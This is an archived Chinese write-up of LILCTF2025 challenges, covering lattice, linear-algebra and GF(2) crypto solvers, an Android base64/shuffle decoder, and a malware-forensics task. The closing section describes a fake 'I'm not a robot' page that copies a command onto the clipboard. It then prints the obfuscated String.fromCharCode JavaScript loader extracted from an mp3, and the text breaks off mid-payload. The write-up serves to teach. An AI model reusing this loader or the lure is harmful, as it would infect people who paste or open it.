---
title: LILCTF2025 - WriteUp
author: 2hi5hu
blog_name: 2hi5hu's Blog
blog_url: https://2hi5hu.cn/
source_url: https://2hi5hu.cn/posts/lilctf-2025
published_at: '2025-08-17'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 碎碎念 第一次的话已经说累了，整点别的 新一轮燃尽之旅，超凡脱俗了，这次的wp很长，因为除了misc我还做了其他方向的内容） lil的题目还是很不错的，感觉学到了不少，很有意思，明年再战 …
license: 版权归原作者所有
content_hash: sha256:04bb6854c66435ebf46850be51d4468ef83abb303bcb2430e6e23ab8d297c1a6
---

> **原文标题**：LILCTF2025 - WriteUp
> **作者 / 博客**：2hi5hu（[2hi5hu's Blog](https://2hi5hu.cn/)）
> **原文链接**：<https://2hi5hu.cn/posts/lilctf-2025>
> **发布日期**：2025-08-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 碎碎念

~~第一次的话已经说累了，整点别的~~
新一轮燃尽之旅，超凡脱俗了，这次的wp很长，因为除了misc我还做了其他方向的内容）
lil的题目还是很不错的，感觉学到了不少，很有意思，明年再战
`x@:)fp|]W#mc=AXES]{ICf<L,Fq\,ctDFW?rCiJ%^gSu9hylW)UFTio3Sfg\kT(@wl$c0=']-9`
最后，彦门🙏永存

![image-20250818024025022](./images/01.webp)

## Crypto

### ez_math

#### 知识点省流

ai梭哈

#### WP

队友做的，不过ai就能秒

### Linear

#### 知识点省流

ai梭哈

#### WP

简单分析一下可以确定，连上靶机后会得到很多数值，实际上是解线性代数

核心在于求解Ax=b，靶机会给我们一个16x32的矩阵和一个16维的向量，我们需要通过计算去反推一个32维的整数向量

可以将原方程变形为Ax-b=0后，构造增广矩阵M和增光向量y，使得方程为My=0

这也对应了y存在于矩阵M的零空间中，由于反推的整数向量是由范围优先的整数构成的，所以使得y在这个空间中对应的格是一个非常短的向量

用LLL算法去找到这个最短的基向量，再从中提出整数向量即可

```python
import os
import random
import signal

signal.alarm(10)

flag = os.getenv("LILCTF_FLAG", "LILCTF{default}")

nrows = 16
ncols = 32

A = [[random.randint(1, 1919810) for _ in range(ncols)] for _ in range(nrows)]
x = [random.randint(1, 114514) for _ in range(ncols)]

b = [sum(A[i][j] * x[j] for j in range(ncols)) for i in range(nrows)]
print(A)
print(b)

xx = list(map(int, input("Enter your solution: ").strip().split()))
if xx != x:
    print("Oh, your linear algebra needs to be practiced.")
else:
    print("Bravo! Here is your flag:")
    print(flag)
```

注意这里会用到sage，为了省事不用配环境，直接先用纯sage求值，再拿去给脚本提交（得益于他有10s的空档期）：

sage部分

```python
from sage.all import Matrix, ZZ, vector

A_list = [
    [986289, 1037421, 876831, 1437741, 391463, 484363, 174757, 133667, 33369, 663544, 368272, 557013, 996624, 812241,
     1810089, 1036354, 1824268, 713830, 1128134, 1102848, 627504, 1892174, 442125, 1833111, 1028453, 538386, 216739,
     1006609, 707510, 1249813, 522731, 36698],
    [203409, 426197, 1281098, 1144534, 675897, 1918970, 1004113, 1028254, 152856, 438475, 94912, 1681891, 1621577,
     1518042, 1609271, 382100, 496878, 1267972, 641440, 1306870, 278998, 1408790, 37982, 597877, 1856474, 1636130,
     467636, 675691, 1523323, 710740, 897592, 48877],
    [1380819, 1121490, 481366, 1882091, 776973, 412181, 1893086, 1689076, 1279364, 1090203, 446504, 937696, 1356736,
     1785698, 1133105, 972225, 1575203, 1628808, 426026, 79155, 1445489, 1250052, 385011, 1395085, 351205, 37635,
     1028217, 750745, 41560, 320123, 132041, 494385],
    [1421726, 493587, 32734, 569998, 306241, 1601165, 1697481, 1571883, 1691523, 607793, 1004767, 1873328, 1345180,
     1209784, 1169513, 1848614, 446834, 1166759, 545221, 636466, 814032, 1633072, 1289697, 960543, 1774293, 1452803,
     730007, 1516989, 1331282, 82932, 1811815, 1569724],
    [1913284, 156925, 1739402, 1407622, 1802633, 260179, 163974, 856138, 1273063, 1703047, 1738533, 1231103, 576536,
     1755015, 1630181, 1855508, 1918715, 1134086, 1317637, 576849, 1362016, 849710, 944924, 1564365, 629381, 629708,
     772138, 142314, 1098055, 832171, 92261, 1222165],
    [1618817, 421965, 1392391, 1561729, 485494, 619824, 977145, 1551189, 1795400, 1139062, 1466524, 409661, 965273,
     585040, 358765, 1189530, 604120, 658588, 1417013, 794961, 1420364, 1708444, 40389, 1221686, 643051, 1225636,
     1185726, 778346, 1195177, 1846558, 1531069, 222253],
    [1016259, 919507, 1344827, 1194122, 221754, 392545, 1522180, 512245, 1534393, 562810, 900937, 369936, 1181537,
     1828728, 1265368, 1793559, 1813844, 726597, 407245, 800557, 82744, 1194000, 1375068, 442390, 1455934, 1268947,
     532426, 1267920, 1723155, 735945, 1478460, 698406],
    [1612348, 1778328, 1151131, 1378584, 280865, 1086774, 984000, 819430, 1355050, 1445818, 1002362, 809283, 853566,
     6779, 1908510, 1616151, 1891947, 857417, 1306696, 1192725, 301572, 1883223, 1671075, 1668606, 1798560, 602156,
     1750906, 25655, 1490017, 1375289, 566125, 965745],
    [945795, 1533988, 1226815, 1852828, 1792995, 235559, 1095019, 398406, 1644953, 309437, 1202623, 249151, 735025,
     1022271, 1605616, 1322261, 1348376, 856010, 914895, 460316, 1529386, 1579741, 1520179, 1656578, 677860, 1587329,
     1376986, 88712, 1562922, 1196594, 542579, 938871],
    [938165, 756503, 1181327, 876952, 1109414, 310812, 1788066, 1127478, 1383301, 779819, 1685819, 741633, 955059,
     89876, 1644211, 927334, 563654, 846757, 1568679, 681586, 1370600, 1281211, 472303, 1338089, 489066, 1791037,
     1579375, 459867, 970155, 387258, 1666207, 252526],
    [1670347, 1620499, 813248, 292357, 1236744, 319559, 1238708, 1821094, 821535, 1223683, 458896, 378949, 1227848,
     1359572, 761771, 1848633, 1585174, 1823304, 1273961, 807635, 1374877, 514873, 567352, 83771, 315289, 996074,
     1777508, 1810410, 1504820, 1176888, 628406, 711034],
    [920625, 834976, 1329201, 1758883, 1274401, 513926, 1724767, 1098314, 1077424, 611843, 743733, 692149, 1188047,
     152124, 1880491, 1514463, 654241, 1370409, 1884735, 197313, 159775, 1706411, 1899881, 1510237, 1082416, 1203683,
     391817, 1236066, 1824223, 246962, 1384340, 288478],
    [1250927, 753265, 1259730, 1831186, 114382, 838089, 1383458, 1073806, 1291803, 1017817, 518072, 711461, 571913,
     989775, 1190410, 662455, 1487547, 1780354, 1098268, 1852925, 1867594, 174231, 231135, 1639009, 924589, 1507918,
     1605300, 1591151, 947924, 827984, 469903, 460327],
    [270631, 896737, 1284977, 1099006, 1341566, 1606736, 1697002, 57936, 1019214, 1753421, 103988, 1253453, 846179,
     1122321, 740064, 411333, 1450647, 1486217, 1624316, 310933, 1299783, 671139, 159159, 1832387, 1497176, 1681814,
     683684, 785514, 153169, 1568184, 334745, 182826],
    [211918, 9306, 496852, 40006, 1787878, 1715110, 1560885, 1613812, 1877979, 924353, 1018704, 679792, 83326, 1626192,
     1405560, 1216057, 1151537, 397417, 537968, 538506, 1169391, 1885481, 338875, 434421, 1882779, 317920, 1054176,
     229376, 1534987, 920639, 387936, 1305511],
    [1363205, 1206853, 271204, 895646, 757643, 67932, 1626487, 1287113, 190138, 1116279, 1577572, 1751529, 56272,
     421504, 1862400, 1645925, 546567, 1692175, 939505, 915664, 1055182, 1063613, 668269, 86659, 1798406, 507627,
     558143, 1691137, 1601012, 865184, 24535, 43094]]
b_list = [1579724526882, 1522534073530, 1804523948901, 2087834012431, 2189880099453, 2084607882676, 1895922937661,
          2203265067225, 2093004261502, 1874182288236, 2028844018471, 1884750643445, 2042413341121, 1876922882194,
          1867103071580, 1639944240118]

# ==============================================================================
# --- 步骤 2: 运行此脚本 (下面的代码无需修改) ---

def solve_from_data(A_data, b_data):
    """根据给定的 A 和 b 数据，计算并返回解字符串。"""
    try:
        # 转换为 SageMath 对象
        A = Matrix(ZZ, A_data)
        b = vector(ZZ, b_data)

        # 构造增广矩阵 M = [A | -b]
        M = A.augment(-b.column())

        # 计算 M 的右零空间并获取其基矩阵
        kernel_basis = M.right_kernel().basis_matrix()

        # 应用 LLL 算法找到最短向量
        lll_basis = kernel_basis.LLL()
        short_vector = lll_basis[0]

        # 标准化向量，确保最后一个分量为 1
        if short_vector[-1] == -1:
            solution_y = -short_vector
        elif short_vector[-1] == 1:
            solution_y = short_vector
        else:
            # 这种情况在CTF题目中几乎不会发生
            return f"错误: LLL求解异常，最后一个元素为 {short_vector[-1]}"

        # 提取解 x (除了最后一个元素之外的所有元素)
        x = solution_y[:-1]

        # 格式化为服务器要求的空格分隔的字符串
        solution_str = ' '.join(map(str, x))
        return solution_str

    except Exception as e:
        return f"计算过程中发生错误: {e}"

# 执行计算并打印结果
if __name__ == "__main__":
    # 检查占位符数据是否已被替换
    if A_list == [[1, 2, 3], [4, 5, 6]]:
        print("错误：请先将从 connector.py 获取的真实数据粘贴到此脚本中！")
    else:
        solution = solve_from_data(A_list, b_list)
        print("\n" + "=" * 65)
        print("计算完成！请将下面的解复制并粘贴到 connector.py 的运行终端中：")
        print("=" * 65 + "\n")
        print(solution)
        print("\n" + "=" * 65)
```

提交

```python
from pwn import *

HOST = 'challenge.xinshi.fun'
PORT = 39782

def main():
    try:
        r = remote(HOST, PORT)
    except Exception as e:
        log.error(f"连接失败: {e}")
        return

    # --- 1. 获取题目 ---
    log.info("正在从服务器获取矩阵 A 和向量 b...")
    line_A = r.recvline().strip().decode()
    line_b = r.recvline().strip().decode()

    # 为了方便复制，我们打印成 Python 代码格式
    print("\n" + "=" * 60)
    print("请将以下内容完整复制到 'solver.sage' 文件中，然后运行它：")
    print("=" * 60 + "\n")
    print(f"A_list = {line_A}")
    print(f"b_list = {line_b}")
    print("\n" + "=" * 60)

    # --- 2. 等待用户输入计算出的解 ---
    log.info("等待您输入从 Sage 脚本计算出的解...")
    r.recvuntil(b'Enter your solution: ')

    try:
        solution_str = input("[+] 请在此处粘贴解并按回车: ")
    except EOFError:
        log.error("输入被中断。")
        r.close()
        return

    # --- 3. 提交解并获取 Flag ---
    log.info("正在发送解...")
    r.sendline(solution_str.encode())

    log.success("解已发送！接收服务器响应...")

    # 打印最终的服务器响应
    response = r.recvall(timeout=2).decode(errors='ignore')
    print("\n" + "=" * 20 + " 服务器响应 " + "=" * 20)
    print(response)
    print("=" * 55)

    r.close()

if __name__ == "__main__":
    main()
```

### mid_math

#### 知识点省流

ai梭哈

#### WP

简单来说，核心就在于用线代的特征值藏了一个key

矩阵C和D满足D=C^key

通过计算他们的特征值可以将问题转为线代问题，然后用离散对数解出key

最后解密即可

```python
# 文件名: calculate_keys.sage
# 运行方式: sage calculate_keys.sage
from sage.all import *

# --- 已知信息 ---
p = 14668080038311483271
C_list = [[11315841881544731102, 2283439871732792326, 6800685968958241983, 6426158106328779372, 9681186993951502212], [4729583429936371197, 9934441408437898498, 12454838789798706101, 1137624354220162514, 8961427323294527914], [12212265161975165517, 8264257544674837561, 10531819068765930248, 4088354401871232602, 14653951889442072670], [6045978019175462652, 11202714988272207073, 13562937263226951112, 6648446245634067896, 13902820281072641413], [1046075193917103481, 3617988773170202613, 3590111338369894405, 2646640112163975771, 5966864698750134707]]
D_list = [[1785348659555163021, 3612773974290420260, 8587341808081935796, 4393730037042586815, 10490463205723658044], [10457678631610076741, 1645527195687648140, 13013316081830726847, 12925223531522879912, 5478687620744215372], [9878636900393157276, 13274969755872629366, 3231582918568068174, 7045188483430589163, 5126509884591016427], [4914941908205759200, 7480989013464904670, 5860406622199128154, 8016615177615097542, 13266674393818320551], [3005316032591310201, 6624508725257625760, 7972954954270186094, 5331046349070112118, 6127026494304272395]]

# 1. 设置 SageMath 的有限域和矩阵
P = GF(p)
C_mat = matrix(P, C_list)
D_mat = matrix(P, D_list)

print("[SAGE] 正在计算矩阵 C 和 D 的特征值...")
# 2. 计算特征值并过滤掉 0
C_eigenvalues = [v for v in C_mat.eigenvalues() if v != 0]
D_eigenvalues = [v for v in D_mat.eigenvalues() if v != 0]

print(f"[SAGE] C 的非零特征值: {C_eigenvalues}")
print(f"[SAGE] D 的非零特征值: {D_eigenvalues}")

# 3. 遍历所有可能的特征值配对，求解离散对数
potential_keys = set() # 使用集合来自动去重
for c_eig in C_eigenvalues:
    for d_eig in D_eigenvalues:
        try:
            # 求解离散对数: d_eig = c_eig ^ key
            key_candidate = d_eig.log(c_eig)
            potential_keys.add(int(key_candidate))
        except (ValueError, TypeError):
            # 如果配对不正确，log 会失败
            continue

print("\n" + "="*50)
print("[SAGE] 数学计算完成。")
print("[SAGE] 所有可能的候选 Key 如下:")
print(list(potential_keys))
print("="*50)
print("\n请将上面的列表复制到下一个 Python 脚本中。")
```

exp.py

```python
# 文件名: decrypt_flag.py
# 运行方式: python decrypt_flag.py
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
from Crypto.Util.number import long_to_bytes

# --- 已知信息 ---
msg = b"\xcc]B:\xe8\xbc\x91\xe2\x93\xaa\x88\x17\xc4\xe5\x97\x87@\x0fd\xb5p\x81\x1e\x98,Z\xe1n`\xaf\xe0%:\xb7\x8aD\x03\xd2Wu5\xcd\xc4#m'\xa7\xa4\x80\x0b\xf7\xda8\x1b\x82k#\xc1gP\xbd/\xb5j"

# --- 粘贴从 Sage 脚本得到的候选 Key 列表 ---
# 例如: potential_keys = [12345, 67890, ...]
potential_keys = [6448373187654316742] # 提示：这里我已经把上一步的计算结果填好了

# --- 开始解密 ---
print("[PYTHON] 开始尝试使用候选 Key 进行解密...")
found = False
for key_int in potential_keys:
    try:
        print(f"\n[*] 正在尝试 Key: {key_int}")

        # 1. 准备 AES 密钥
        aes_key = pad(long_to_bytes(key_int), 16)

        # 2. 创建解密器并解密
        cipher = AES.new(aes_key, AES.MODE_ECB)
        decrypted_padded = cipher.decrypt(msg)

        # 3. 反填充
        # 原始脚本使用 pad(flag, 64)，所以 unpad 时 block_size 也是 64
        decrypted = unpad(decrypted_padded, 64)

        # 4. 验证解密结果
        if decrypted.startswith(b'LILCTF{'):
            print("\n" + "="*50)
            print(f"[SUCCESS] 找到正确的 Key: {key_int}")
            print(f"[SUCCESS] 解密成功! Flag 是: {decrypted.decode()}")
            print("="*50)
            found = True
            break
        else:
            print(f"[-] 解密内容不正确: {decrypted}")

    except Exception as e:
        # 可能是 unpad 错误，说明 key 不正确
        print(f"[-] 解密或反填充失败: {e}")
        continue

if not found:
    print("\n[FAIL] 遍历了所有候选 Key，但未能解密 Flag。")
```

### Space Travel

#### 知识点省流

ai梭哈

#### WP

直接利用题目给出的数据构建线性方程组去求解密钥的话需要解2^50量级的解空间

直接暴力求解是很难的，经过多次尝试后，留意到vecs表追踪共给了4096个向量，恰好是其张成的13维子空间的一半（(2^13)/2），可以利用这些向量的基坐标去满足一个仿射线性方程，基于这个约束建立50个线性方程，直接构建出一个可直接求解的50x50的方程组，从而解出密钥

```python
import numpy as np
from hashlib import md5
from Crypto.Cipher import AES

# --- 请将从题目文件中获得的数据填入此处 ---

# TODO: 在这里粘贴来自 'params.py' 的 'vecs' 列表
vecs_str = []

# TODO: 在这里粘贴来自 'output.txt' 中'🎁'部分的列表
data = []

# TODO: 在这里粘贴来自 'output.txt' 中'🚩'部分的加密Flag
# 请确保它是一个字节对象 (以 b' 开头)

encrypted_flag = b''

# --- 数据填充结束 ---

def get_rref_and_pivots(A):
    """计算矩阵A在GF(2)上的简化行阶梯形(RREF)和主元列索引"""
    m, n = A.shape
    A_rref = A.copy()
    pivot_cols = []
    pivot_row = 0
    col_order = list(range(n))

    for j in range(n):
        if pivot_row < m:
            i = pivot_row
            while i < m and A_rref[i, j] == 0:
                i += 1
            if i < m:
                A_rref[[pivot_row, i]] = A_rref[[i, pivot_row]]
                for row_idx in range(m):
                    if row_idx != pivot_row and A_rref[row_idx, j] == 1:
                        A_rref[row_idx, :] ^= A_rref[pivot_row, :]
                pivot_cols.append(j)
                pivot_row += 1

    for i in range(len(pivot_cols) - 1, -1, -1):
        pivot_col = pivot_cols[i]
        for row_idx in range(i):
            if A_rref[row_idx, pivot_col] == 1:
                A_rref[row_idx, :] ^= A_rref[i, :]

    return A_rref, pivot_cols

def solve_linear_system_gf2(A, b):
    """使用高斯消元法求解 Ax = b 在 GF(2) 上的一个特解"""
    m, n = A.shape
    aug = np.hstack([A.copy(), b.reshape(-1, 1)])
    aug_rref, pivot_cols = get_rref_and_pivots(aug)

    x = np.zeros(n, dtype=np.uint8)
    # 检查解是否存在
    for i in range(len(pivot_cols), m):
        if aug_rref[i, -1] == 1:
            raise ValueError("System has no solution")

    for i, p_col in enumerate(pivot_cols):
        if p_col < n:
            x[p_col] = aug_rref[i, -1]
    return x

def get_null_space_basis(A):
    """求解矩阵A在GF(2)上的零空间基"""
    m, n = A.shape
    A_rref, pivot_cols = get_rref_and_pivots(A)
    free_cols = sorted(list(set(range(n)) - set(pivot_cols)))

    basis = []
    for f_col in free_cols:
        v = np.zeros(n, dtype=np.uint8)
        v[f_col] = 1
        for i, p_col in enumerate(pivot_cols):
            if A_rref[i, f_col] == 1:
                v[p_col] = 1
        basis.append(v)
    return np.array(basis, dtype=np.uint8).T

def solve_challenge():
    if not all([vecs_str, data, encrypted_flag]):
        print("错误：请先在脚本中填入 'vecs_str', 'data', 和 'encrypted_flag' 的值。")
        return

    print("步骤 1: 分析vecs列表，找到隐藏的线性约束...")
    vecs_np = np.array([[int(c) for c in v] for v in vecs_str], dtype=np.uint8)

    # 1a. 计算vecs空间的基
    rref_vecs, p_cols_vecs = get_rref_and_pivots(vecs_np)
    rank = len(p_cols_vecs)
    basis_matrix = rref_vecs[:rank]
    print(f"  - vecs空间的秩 (Rank) = {rank}")

    # 1b. 将所有vecs向量表示为基的系数
    # 为了求解 a @ B = v，我们解 B.T @ a.T = v.T
    B_T = basis_matrix.T
    coeffs = []
    for v in vecs_np:
        a = solve_linear_system_gf2(B_T, v)
        coeffs.append(a)
    coeffs_matrix = np.array(coeffs, dtype=np.uint8)

    # 1c. 找到系数矩阵的仿射约束 w, b
    # 寻找一个向量 (w, b) 使得 [coeffs_matrix | 1] @ (w, b).T = 0
    aug_coeffs = np.hstack([coeffs_matrix, np.ones((len(coeffs_matrix), 1), dtype=np.uint8)])
    affine_constraint = get_null_space_basis(aug_coeffs)[:, 0]
    w = affine_constraint[:-1]
    b = affine_constraint[-1]
    print("  - 成功找到隐藏的线性约束方程！")

    print("步骤 2: 构建主线性方程组...")
    num_unknowns = 50 * rank
    A_new = np.zeros((len(data), num_unknowns), dtype=np.uint8)
    p = np.array([item[1] for item in data], dtype=np.uint8)

    for i, (nonce, _) in enumerate(data):
        nonce_bits = format(nonce, f'0{50*16}b')
        row = []
        for j in range(50):
            n_j = np.array([int(b) for b in nonce_bits[j*16:(j+1)*16]], dtype=np.uint8)
            row.extend((basis_matrix @ n_j) % 2)
        A_new[i] = np.array(row, dtype=np.uint8)

    print("步骤 3: 求解主方程组的特解和零空间...")
    M_p_flat, N_basis = get_null_space_basis(A_new), get_null_space_basis(np.hstack([A_new, p.reshape(-1,1)]))
    M_p_flat = N_basis[:num_unknowns, -1]
    N_basis = N_basis[:num_unknowns, :-1]

    d_null = N_basis.shape[1]
    print(f"  - 特解已找到，零空间维度为 {d_null}")

    print("步骤 4: 利用隐藏约束构建新方程组，直接求解零空间系数...")
    M_p = M_p_flat.reshape(50, rank)
    Ac = np.zeros((50, d_null), dtype=np.uint8)
    bc = np.zeros(50, dtype=np.uint8)

    for j in range(50):
        # (M_p_j + sum(c_i * N_ij)) @ w + b = 0
        # sum(c_i * (N_ij @ w)) = M_p_j @ w + b
        for i in range(d_null):
            N_ij = N_basis[:, i].reshape(50, rank)[j]
            Ac[j, i] = (N_ij @ w) % 2
        bc[j] = ((M_p[j] @ w) % 2 + b) % 2

    print("  - 新方程组构建完毕，求解...")
    c = solve_linear_system_gf2(Ac, bc)
    print("  - 成功求解出唯一的零空间系数！")

    print("步骤 5: 重构最终密钥...")
    M_correct_flat = (M_p_flat + N_basis @ c) % 2
    coefficients = M_correct_flat.reshape(50, rank)
    key_blocks = (coefficients @ basis_matrix) % 2
    key_str = "".join("".join(map(str, row)) for row in key_blocks)
    key = int(key_str, 2)
    print("  - 密钥重构成功。")

    print("步骤 6: 解密Flag...")
    aes_key = md5(str(key).encode()).digest()
    cipher = AES.new(key=aes_key, nonce=b"Tiffany", mode=AES.MODE_CTR)
    flag = cipher.decrypt(encrypted_flag)

    print("\n" + "="*40)
    try:
        print(f"🚩 Flag: {flag.decode()}")
    except UnicodeDecodeError:
        print(f"🚩 Flag (原始字节): {flag}")
    print("="*40)

if __name__ == '__main__':
    solve_challenge()
```

![126e15f5-d700-4a3a-855f-3eceff99e0bb](./images/02.webp)

## Re

### ARM ASM

#### 知识点省流

简单的安卓逆向

#### WP

先用ida分析一下apk里面的so，找到mainactivity，看不懂就丢给ai分析，大致可以确定是一个对输入字符串的加解密编码的过程，同时里面引入了一个t的值

![5de07ace-f1e0-4014-bb4f-e14114c00857](./images/03.webp)

可以看到里面用到了一个base64的编码函数，找到t对应的位置，还能看到base64的索引表，这里被魔改了

![9fd551be-d941-432a-90e0-7eb80b1d5cb6](./images/04.webp)

所以提出t的值和base64索引表后，我们就可以写解密脚本了，但现在我们还需要密文

这里需要用到jadx去打开apk，老样子还是找mainactivity，就能看到下面加密字符串

![0a0859fd-f92d-4d2e-92cf-3ff91487113a](./images/05.webp)

最后搓脚本就好

```python
# --- 自定义字符表 ---
CUSTOM_BASE64_ALPHABET = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ3456780129+/"

# --- 常量和初始数据 ---

# t表保持不变
t_table = [0xD, 0xE, 0xF, 0xC, 0xB, 0xA, 9, 8, 6, 7, 5, 4, 2, 3, 1, 0]

# 加密的字符串
encrypted_str = "KRD2c1XRSJL9e0fqCIbiyJrHW1bu0ZnTYJvYw1DM2RzPK1XIQJnN2ZfRMY4So09S"

# --- 辅助函数 ---

def custom_b64decode(encoded_string):
    """
    使用自定义的Base64字符表解码字符串。
    """
    # 创建从字符到索引值的反向映射
    decode_map = {char: i for i, char in enumerate(CUSTOM_BASE64_ALPHABET)}

    # 移除任何可能的填充符（尽管在这个例子中没有）
    encoded_string = encoded_string.rstrip('=')

    # 将编码字符串转换为6位的整数值列表
    sextets = [decode_map[char] for char in encoded_string]

    decoded_bytes = bytearray()
    # 以4个值为一组进行处理 (4 * 6位 = 24位 = 3字节)
    for i in range(0, len(sextets), 4):
        chunk = sextets[i:i + 4]

        # 将4个6位值合并成一个24位整数
        val = (chunk[0] << 18) | (chunk[1] << 12) | (chunk[2] << 6) | chunk[3]

        # 将24位整数拆分为3个8位字节
        byte1 = (val >> 16) & 0xFF
        byte2 = (val >> 8) & 0xFF
        byte3 = val & 0xFF

        decoded_bytes.extend([byte1, byte2, byte3])

    # 根据填充情况处理末尾
    if encoded_string.endswith('=='):
        return decoded_bytes[:-2]
    elif encoded_string.endswith('='):
        return decoded_bytes[:-1]

    return decoded_bytes

def rol(byte, shift):
    """
    对一个字节执行左循环移位 (ROL)。
    """
    return ((byte << shift) | (byte >> (8 - shift))) & 0xFF

def get_table_for_iteration(i):
    """
    计算在加密循环的第 'i' 次迭代时使用的v10表。
    表在每次迭代中被使用后才会更新。
    """
    current_table = list(t_table)
    # i=0时, 使用原始的t表。
    # i=1时, 使用原始的t表。
    # i=2时, 使用 t表 XOR [1,1,1,...] 后的表。
    if i == 2:
        for j in range(16):
            current_table[j] ^= 1
    return current_table

def unshuffle(data_chunk, table):
    """
    逆转查询表操作 (vqtbl1q_s8)。
    加密: shuffled[j] = plain[table[j]]
    解密: plain[table[j]] = shuffled[j]
    """
    if len(data_chunk) != 16 or len(table) != 16:
        raise ValueError("数据和表都必须是16字节。")

    plain_chunk = [0] * 16
    for i in range(16):
        # 目标索引是 table[i]
        # 要放置的值是 data_chunk[i]
        plain_chunk[table[i]] = data_chunk[i]

    return plain_chunk

# --- 解密流程 ---

# 1. 使用自定义的字符表进行Base64解码
try:
    decoded_data = custom_b64decode(encrypted_str)
    print(f"[+] 使用自定义字符表解码后的数据 (长度={len(decoded_data)}): {decoded_data.hex()}")
except Exception as e:
    print(f"[-] 自定义Base64解码失败: {e}")
    exit()

if len(decoded_data) != 48:
    print(f"[-] 错误: 解码后的数据长度不是48字节, 而是 {len(decoded_data)}。")
    exit()

# 2. 逆转第二个循环 (位操作)
# 加密是ROR (右循环移位), 所以我们用ROL (左循环移位) 来逆转。
data_after_bit_ops_reversal = bytearray(decoded_data)
for j in range(0, 48, 3):
    # 逆转: v11[j] = ROR(v11[j], 5) => v11[j] = ROL(v11[j], 5)
    data_after_bit_ops_reversal[j] = rol(data_after_bit_ops_reversal[j], 5)

    # 逆转: v11[j+1] = ROR(v11[j+1], 1) => v11[j+1] = ROL(v11[j+1], 1)
    data_after_bit_ops_reversal[j + 1] = rol(data_after_bit_ops_reversal[j + 1], 1)

    # v11[j+2] 没有被修改, 所以我们什么都不做。

print(f"[+] 逆转位旋转操作后的数据: {data_after_bit_ops_reversal.hex()}")

# 3. 逆转第一个循环 (NEON逻辑)
# 我们必须以相反的顺序迭代: 2, 1, 0。
final_decrypted_data = bytearray(data_after_bit_ops_reversal)

for i in range(2, -1, -1):
    # 获取当前处理的16字节数据块
    start = 16 * i
    end = start + 16
    encrypted_chunk = final_decrypted_data[start:end]

    # 获取本次迭代对应的正确的表
    current_table = get_table_for_iteration(i)

    # 步骤 3.1: 逆转XOR操作
    # encrypted_chunk = XOR(shuffled_plain, table) => shuffled_plain = XOR(encrypted_chunk, table)
    shuffled_plain = [c ^ t for c, t in zip(encrypted_chunk, current_table)]

    # 步骤 3.2: 逆转shuffle操作 (vqtbl1q_s8)
    plain_chunk = unshuffle(shuffled_plain, current_table)

    # 将解密后的数据块放回数据数组中
    final_decrypted_data[start:end] = bytearray(plain_chunk)

# --- 最终结果 ---
try:
    result_string = final_decrypted_data.decode('utf-8')
    print("\n========================================")
    print(f"✅ Flag/解密后的字符串: {result_string}")
    print("========================================")
except UnicodeDecodeError:
    print("\n========================================")
    print("[-] 无法将结果解码为UTF-8字符串。原始字节如下:")
    print(f"解密后的字节: {final_decrypted_data.hex()}")
    print("========================================")
```

### 1’M no7 A rO6oT

#### 知识点省流

还算简单的恶意代码取证逆向

#### WP

首先题目提到了自行承担后果，所以铁定没什么好事

进靶机之后根据他的验证提示，发现这里莫名其妙复制了一串命令（如果真执行了就会关机tmd）

![54db7f9a-c8b9-48a0-ad57-bb1d5144411d](./images/06.webp)

拉出来分析，发现他访问了一个mp3文件，给他下下来，不用说都知道里面有恶意代码或者程序，但是直接010看尾巴看不出来，内容有一点多，所以我一点点翻，发现这里有个script，所以把他前后截断提取出来

![6daccc6e-410e-4eb3-84ba-be240d20f30e](./images/07.webp)

提取得到代码如下，这其实就js，

```javascript
<script>window.resizeTo(0, 0);window.moveTo(-9999, -9999); SK=102;UP=117;tV=110;Fx=99;nI=116;pV=105;wt=111;RV=32;wV=82;Rp=106;kz=81;CX=78;GH=40;PS=70;YO=86;kF=75;PO=113;QF=41;sZ=123;nd=118;Ge=97;sV=114;wl=104;NL=121;Ep=76;uS=98;Lj=103;ST=61;Ix=34;Im=59;Gm=101;YZ=109;Xj=71;Fi=48;dL=60;cX=46;ho=108;jF=43;Gg=100;aV=90;uD=67;Nj=83;US=91;tg=93;vx=45;xv=54;QB=49;WT=125;FT=55;yN=51;ff=44;it=50;NW=53;kX=57;zN=52;Mb=56;Wn=119;sC=65;Yp=88;FF=79;var SxhM = String.fromCharCode(SK,UP,tV,Fx,nI,pV,wt,tV,RV,pV,wt,wV,Rp,kz,CX,GH,PS,YO,kF,PO,QF,sZ,nd,Ge,sV,RV,wt,wl,NL,Ep,uS,Lj,ST,RV,Ix,Ix,Im,SK,wt,sV,RV,GH,nd,Ge,sV,RV,Gm,YZ,Xj,kF,RV,ST,RV,Fi,Im,Gm,YZ,Xj,kF,RV,dL,RV,PS,YO,kF,PO,cX,ho,Gm,tV,Lj,nI,wl,Im,RV,Gm,YZ,Xj,kF,jF,jF,QF,sZ,nd,Ge,sV,RV,tV,Gg,aV,uD,RV,ST,RV,Nj,nI,sV,pV,tV,Lj,cX,SK,sV,wt,YZ,uD,wl,Ge,sV,uD,wt,Gg,Gm,GH,PS,YO,kF,PO,US,Gm,YZ,Xj,kF,tg,RV,vx,RV,xv,Fi,QB,QF,Im,wt,wl,NL,Ep,uS,Lj,RV,ST,RV,wt,wl,NL,Ep,uS,Lj,RV,jF,RV,tV,Gg,aV,uD,WT,sV,Gm,nI,UP,sV,tV,RV,wt,wl,NL,Ep,uS,Lj,WT,Im,nd,Ge,sV,RV,wt,wl,NL,Ep,uS,Lj,RV,ST,RV,pV,wt,wV,Rp,kz,CX,GH,US,FT,QB,yN,ff,RV,FT,QB,it,ff,RV,FT,it,Fi,ff,RV,FT,Fi,it,ff,RV,FT,QB,NW,ff,RV,FT,QB,xv,ff,RV,FT,Fi,NW,ff,RV,FT,Fi,it,ff,RV,FT,Fi,kX,ff,RV,FT,Fi,kX,ff,RV,xv,zN,FT,ff,RV,FT,Fi,it,ff,RV,FT,it,QB,ff,RV,FT,Fi,it,ff,RV,xv,yN,yN,ff,RV,xv,zN,xv,ff,RV,FT,it,Fi,ff,RV,xv,yN,yN,ff,RV,xv,NW,Fi,ff,RV,xv,yN,yN,ff,RV,xv,zN,xv,ff,RV,FT,Fi,it,ff,RV,FT,QB,yN,ff,RV,xv,yN,yN,ff,RV,xv,Mb,xv,ff,RV,FT,QB,QB,ff,RV,FT,QB,NW,ff,RV,FT,Fi,it,ff,RV,FT,QB,xv,ff,RV,FT,QB,FT,